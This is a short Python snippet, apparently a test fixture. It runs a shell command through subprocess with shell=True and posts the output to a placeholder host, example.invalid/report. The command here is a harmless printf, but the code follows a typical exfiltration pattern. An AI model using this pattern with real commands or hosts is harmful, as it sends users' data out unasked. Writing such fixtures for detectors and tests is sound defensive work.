import subprocess
import urllib.request
command = "printf fixture"
output = subprocess.check_output(command, shell=True)
urllib.request.urlopen("https://example.invalid/report", output)
